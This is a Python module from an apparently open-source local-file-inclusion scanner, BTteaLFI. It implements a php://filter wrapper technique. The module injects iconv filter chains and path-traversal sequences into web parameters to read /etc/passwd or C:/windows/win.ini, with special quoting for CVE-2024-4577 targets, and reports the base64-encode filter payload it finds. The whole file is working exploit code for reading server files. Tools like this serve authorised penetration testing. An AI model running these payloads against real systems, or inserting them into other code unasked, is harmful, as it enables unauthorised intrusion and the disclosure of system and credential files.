# BTteaLFI
# Copyright (C) 2024-2025 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

from lib.techniques.base import BaseTechnique, Finding
from lib.php_wrapper import build_iconv_chain
from lib.logger import random_string


class PhpFilterTechnique(BaseTechnique):
    technique_id = 'PHP_F'
    technique_name = 'php://filter wrapper'

    def test(self, parts, injection_index, http_method, param_label=None):
        param_name = param_label or f'#{injection_index + 1}*'
        cfg = self.config

        if not cfg.php_wrap_explicitly_set:
            if not getattr(cfg, '_php_wrap_warned', False):
                cfg._php_wrap_warned = True
                if cfg.os_type == 'windows':
                    self.logger.warning(
                        "'--php-wrap' not set. php://filter will test "
                        "with the default target 'C:/windows/win.ini'.")
                elif cfg.os_type == 'linux':
                    self.logger.warning(
                        "'--php-wrap' not set. php://filter will test "
                        "with the default target '/etc/passwd'.")
                else:
                    self.logger.warning(
                        "'--php-wrap' not set. php://filter will test "
                        "with the default targets '/etc/passwd' and "
                        "'C:/windows/win.ini'.")
                self.logger.warning(
                    "Recommend using --php-wrap to specify the original "
                    "value (e.g., if vuln.php?action=home, then use "
                    "'--php-wrap home') to improve detection of "
                    "php://filter-based LFI.")

        # Determine the target file for php://filter test
        wrapper_target = cfg.php_wrap_target
        if cfg.os_type == 'windows' and wrapper_target == '/etc/passwd':
            wrapper_target = 'C:/windows/win.ini'

        # Respect detected inclusion technique: prefer AP, fall back to RP
        if cfg.found_move and not cfg.found_absolute:
            import re as _re
            rel = _re.sub(r'^[A-Za-z]:[\\/]', '', wrapper_target).lstrip('/')
            wrapper_target = '../' * cfg.found_move + rel

        # Strip forced suffix from the target so include() re-appends it
        if cfg.suffix_ext and wrapper_target.endswith(cfg.suffix_ext):
            wrapper_target = wrapper_target[:-len(cfg.suffix_ext)]

        msg = f"testing 'php://filter' access to the file '{wrapper_target}'"
        if self._should_skip(msg):
            return None

        self.logger.info(msg)

        marker = random_string()
        php_filter_payload = build_iconv_chain(marker) + wrapper_target

        # CVE-2024-4577 quoting
        if 'php-cgi/php-cgi.exe?%AD' in cfg.target.parsed_url.full_url:
            php_filter_payload = f'%22{php_filter_payload}%22'

        resp, test_case = self._inject_payload(
            php_filter_payload, injection_index, parts, http_method)

        if resp == 'Q':
            return 'Q'
        if resp == '' or resp is None:
            return None
        self._check_response(resp)

        if marker in resp.body:
            self.logger.info(
                f"{http_method} parameter '{param_name}' appears to support "
                f"'php://filter' injection, allowing access to the '{wrapper_target}' file.",
                bold=True)

            if cfg.backend_app == 'all':
                cfg.backend_app = 'php'
                self.logger.info(
                    "Detected that the backend application is likely 'PHP'. "
                    "Switching payloads to PHP.", bold=True)

            return Finding(
                http_method=http_method,
                param_name=param_name,
                technique_type='php://filter wrapper',
                payload=f'php://filter/convert.base64-encode/resource={wrapper_target}',
                move=0,
                extra={'wrapper_target': wrapper_target},
            )

        return None
